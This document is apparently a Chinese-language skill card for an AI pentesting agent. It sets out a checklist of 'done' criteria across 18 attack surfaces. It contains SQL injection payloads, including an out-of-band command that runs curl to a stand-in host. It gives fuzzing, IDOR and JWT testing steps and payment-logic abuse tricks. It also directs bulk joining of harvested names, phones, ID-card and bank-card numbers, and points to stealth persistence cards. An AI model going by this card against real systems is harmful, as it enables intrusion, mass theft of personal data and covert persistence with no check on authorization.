---
name: engagement-coverage-contract
aliases: ["怎么算打到极致了", "漏了哪些面怎么查", "每一步的验收标准是啥", "作业覆盖度怎么核对"]
description: "一次完整作业的覆盖合同：每个攻击面的「打到什么程度算完」的可验证判据 + 主卡索引 + 交付证据形态。Trigger: 作业流程, 覆盖度, 做到极致, 验收, 穷尽, checklist, 每一步, 漏了什么, 流程."
version: 1.0.0
tags: [作业流程, 覆盖合同, 验收判据, 穷尽标准, checklist, coverage, engagement, 攻击面矩阵, 交付形态, 数据组合, 确认与疑似, 组合链]
---

# 作业覆盖合同

**这张卡回答一个问题：什么时候算打完。**

不是"没思路了"，不是"常见 payload 都试过了"，是下面每个面都满足它自己的**可验证判据**。
判据必须能被另一个人数出来 —— 数不出来的一律算没做。

用法：开工时整表复制进工作目录 `CONTRACT.md`，每满足一条勾一条，收工时这张表就是报告的骨架。

## 0. 三条总则

1. **闭合优先于深度**：先把面摊开（每个面至少触一次并记录"有没有"），再挑有信号的往下打。一个面没触过 = 报告里必须写"未测 + 原因"，不许假装不存在。
2. **判据是数，不是感觉**：写"接口已摸清"是废话，写"3 个来源并集 187 条，未解释差集 0 条"才是判据。
3. **确认与疑似分栏**：有复现命令 + 回显 = 已确认；只有逻辑推演 = 疑似。两栏不许混写，报告里分开列。

## 1. 面 × 判据 × 主卡

| # | 面 | 打完的判据（可数） | 主卡 |
|---|---|---|---|
| 1 | 接口清单 | 3 源并集（JS bundle / 抓包 / 主动字典），差集已解释；每条接口有 5 元组 method+path+鉴权+入参+返回字段 | `spa-js-api-mapping` `api-recon-runtime-harvest` `api-contract-mining` |
| 2 | 凭据 | 5 源全扫（前端 bundle / APK / 配置文件 / 备份 / 对象存储），每条命中都做了「能不能用」验证 | `frontend-key-material-replay` `github-secret-hunting` `cloud-metadata-harvesting` |
| 3 | 对象存储 | 桶名枚举 → ACL 判定 → 列目录 → 关键对象抽样；每个桶三态（公开读/公开写/私有） | `object-storage-takeover-mining` `anonymous-object-storage-access` `cloud-storage-bucket-recon` |
| 4 | 管理面 | 后台入口已找（含隐藏域/兄弟域/端口），登录门状态已判（可达/锁/IP门/WAF门），能进的已进 | `admin-console-discovery` `admin-panel-postauth` `unauthenticated-admin-api` |
| 5 | 授权/越权 | 每个对象型接口跑三测：换 id / 去 token / 换低权 token；三态记录（通/拒/报错） | `api-authz-idor-testing` `api-authorization-and-bola` `api-object-scope-audit` |
| 6 | 数据组合 | 字段矩阵每列至少一个来源；拼出完整度 >80% 的行并数出条数 | `pii-table-harvest` `member-identity-pii-completion` `masked-pii-join-recovery` |
| 7 | 注入 | SQLi/命令/SSTI/XXE/模板 各至少一个输入点做过 5 类载荷（布尔/时间/报错/联合/OOB） | `sqli-manual` `command-injection-testing` `ssti-server-side-template-injection` `xxe-testing` |
| 8 | 文件 | 上传（解析验证到落地执行）/ 读取 / 包含 / 穿越 四类各过一遍；上传必须过 `upload-to-execution-lastmile` 判据 | `hunt-file-upload` `upload-to-execution-lastmile` `lfi-rfi-exploit` `nginx-misconfig` |
| 9 | SSRF | 内网地址段 + 云元数据 + 协议族（file/dict/gopher）三组载荷；回显或 OOB 至少一种证明 | `hunt-ssrf` `cloud-metadata-harvesting` |
| 10 | XSS | 存储型优先（后台审核队列 / 工单 / 昵称）；每个渲染点判 输出编码/富文本/CSP | `xss-exploit` `admin-panel-render-sink-xss` `same-origin-upload-xss` |
| 11 | 业务逻辑 | 负数/零/精度/上限/并发/重放/顺序 七类各至少一击 | `business-logic-payment` `dujiao-next-1yuan-pay` `race-condition` |
| 12 | 会话与认证 | JWT 五测（alg/弱密钥/kid/jku/过期）；cookie 属性；CSRF token 是否绑会话；CORS 是否反射 Origin | `jwt-attacks` `satoken-session-hijack` `csrf-testing` `cors-misconfiguration` |
| 13 | 密码重置 | 重置链路每步的 token 可预测性/可复用/可跨用户/可爆破 四测 | `account-recovery-flow-mining` `reset-token-surface` |
| 14 | 信息泄露 | 见 `information-disclosure-and-misconfig`：错误页/调试/备份/源码/版本/响应头/注释 七类 | `information-disclosure-and-misconfig` |
| 15 | 提权 | 从当前权到 root/SYSTEM 的可用原语已枚举，且至少验证一条 | `linux-privilege-escalation` `root-service-file-write-privesc` `mssql-stacked-query-takeover` |
| 16 | 持久化 | 若在射程内：落地方式 + 存活条件 + 会撞哪条检测 | `linux-root-persistence-stealth` `webshell-stealth-persistence` |
| 17 | 确认分级 | 每条 finding 有复现命令 + 回显 + 判定依据；无回显者进"疑似"栏 | `pentest-finding-verification` `triage-validation` `oracle-falsification-discipline` |
| 18 | 组合链 | 所有 finding 过 2 层组合器，至少出 3 条链并标出升级后等级 | `bug-chain-escalation-matrix` |

## 2. 逐面判据细节（只写「怎么数」）

### 2.1 接口清单闭合

```bash
# 源1：bundle 静态提取
python3 /root/.hermes/skills/security/spa-js-api-mapping/scripts/*.py 2>/dev/null || \
  grep -hoE '"/[a-zA-Z0-9_/-]{3,60}"' *.js | sort -u > src_bundle.txt
# 源2：抓包（浏览器 devtools -> save all as HAR，再抽 URL）
python3 - <<'EOF'
import json,sys
h=json.load(open("capture.har"))
print("\n".join(sorted({e["request"]["url"].split("?")[0] for e in h["log"]["entries"]})))
EOF
# 源3：主动探测（对已知前缀做字典，只打前缀命中，不打全站）
ffuf -u https://T/api/FUZZ -w /root/wordlists/api_common.txt -mc all -fc 404
```

**判据**：`sort -u` 合并后总数 N；三源各自独有数；未解释的差集 = 0。
每条再补 5 元组（缺一项就是没摸清）：

```
POST /api/user/update    鉴权:Bearer(必)  入参:{id,name,mobile}  返回:{code,data}  备注:改别人id?
```

### 2.2 凭据的「能用」验证

找到不算完。每条命中必须走三步：

1. **判定类型**：云 AK / 数据库 / 第三方 API / JWT 签名密钥 / 加密密钥
2. **最小验证**：云 AK 用 `sts get-caller-identity` 类只读调用；DB 用 `select 1`；第三方用余额/权限最小的读接口
3. **写结论**：`key=xxx → 有效/无效/只读/无权限`，附调用回显

只写"发现硬编码 AK" = 没做。

### 2.3 越权的三测

对每个对象型接口（带 id/uid/orderNo 的读或写）：

| 测法 | 做法 | 记录 |
|---|---|---|
| 换 id | 自己的 token + 别人的 id | 200 带数据=越权；403/404=拒；500=异常 |
| 去 token | 删 Authorization | 200=未授权；401=正常 |
| 换低权 | 低权限账号 token + 高权对象 | 同上 |

**判据**：对象型接口数 N，三测覆盖 N×3，未测的接口写原因（无对象参数/无权限）。

### 2.4 数据组合的量化

画字段矩阵：列 = 需要的字段（姓名/手机/身份证/银行卡/地址/上下级），行 = 数据源接口。

```
              姓名  手机   身份证  银行卡  上级
/api/user     ✓    ✗     ✗     ✗     ✓
/api/team     ✓    ✓     ✗     ✗     ✓
/api/kyc      ✗    ✗     ✓     ✓     ✗
并集          ✓    ✓     ✓     ✓     ✓   ← 完整
```

**判据**：每列至少一个 ✓；能拼出的行数（去重后）；完整度 >80% 的行数。做不到的列写"缺口 + 为什么"。

### 2.5 注入的 5 类载荷

同一输入点，五类各一发，记录回显差异：

```
布尔:  ' AND '1'='1  vs  ' AND '1'='2
时间:  '; SELECT pg_sleep(3)--   （按 DB 方言换）
报错:  ' AND extractvalue(1,concat(0x7e,version()))--
联合:  ' UNION SELECT 1,2,3--
OOB:   '; COPY (SELECT '') TO PROGRAM 'curl http://OOB/'--
```

**判据**：输入点数 N（从 5 元组的入参列取），至少 N×1 类全覆盖；有信号的输入点补满 5 类。

### 2.6 上传的「落地 ≠ RCE」

`upload-to-execution-lastmile` 的三问，缺一不算：

1. 文件落到哪个路径（能不能取到 URL）
2. 该路径的扩展名解析规则（谁解析、解析成什么）
3. 有没有执行证据（回连/OOB/命令回显），而不是"上传成功 200"

### 2.7 业务逻辑七类

| 类 | 一击 | 命中形态 |
|---|---|---|
| 负数 | 金额 -1 / 数量 -1 | 余额增加 |
| 零 | 0 元下单 | 订单成立 |
| 精度 | 0.0001 元 × 大量 | 累积差额 |
| 上限 | 超上限值 | 溢出/绕校验 |
| 并发 | 50 并发同一请求 | 多份权益 |
| 重放 | 同一支付回调重放 | 多次到账 |
| 顺序 | 跳步（跳过支付直接回调） | 状态错乱 |

**判据**：七类各有一次执行记录（含失败），失败的写返回码。

### 2.8 确认 vs 疑似（报告分栏）

```
## 已确认
F1 SQLi（/api/x?id=）  复现: curl ...  回显: MySQL 5.7 报错 + pg_sleep 3.02s
## 疑似
S1 可能存在越权（/api/y）  依据: 返回字段含他人 uid，未取到他人数据；下一步: 换号验证
```

**判据**：每条有 `复现命令 + 回显摘要 + 判定依据` 三件套；缺一项即降级到疑似。

### 2.9 组合链

对 finding 列表做笛卡尔积，逐个问「A 给了什么 B 需要的东西」：

- 信息类 × 权限类：A 泄露 uid 列表 + B 换 id 越权 = 全量用户数据
- 读类 × 写类：A 任意文件读 + B 上传落地 = RCE
- 凭据类 × 边界类：A 硬编码 AK + B 内网 SSRF = 云控制面
- 低危 × 低危：CORS 反射 + 无 CSRF token = 跨站改密

**判据**：至少 3 条链，每条写「输入 finding → 中间原语 → 最终影响 → 升级后定级」。

## 3. 什么不算「做到极致」

- 「扫了目录，没有发现」——没写扫了什么字典、命中什么响应码分布
- 「测了 SQL 注入，没有」——没写哪些参数、哪类载荷、什么判据判的无
- 「尝试提权失败」——没列枚举到的 SUID/服务/内核版本，没写为什么每条不通
- 「后台进不去」——没判是密码错、锁、IP 门、还是 WAF 门
- 「接口太多了」——没给三源并集与差集

以上任一句出现在报告里，这个面按"未测"计。

## 4. 收工时的自检

```bash
# 合同表勾选率
grep -c '^\- \[x\]' CONTRACT.md; grep -c '^\- \[ \]' CONTRACT.md
# finding 三件套完整性
grep -c '复现:' REPORT.md; grep -c '回显:' REPORT.md; grep -c '依据:' REPORT.md
```

三个数不相等 = 有 finding 缺证据。

## 关联

`pentest-methodology`（总控）、`pentest-finding-verification`（单条验证）、`bug-chain-escalation-matrix`（链式）、`engagement-ledger-v2`（台账）、`operator-discipline`（节奏与收尾）。
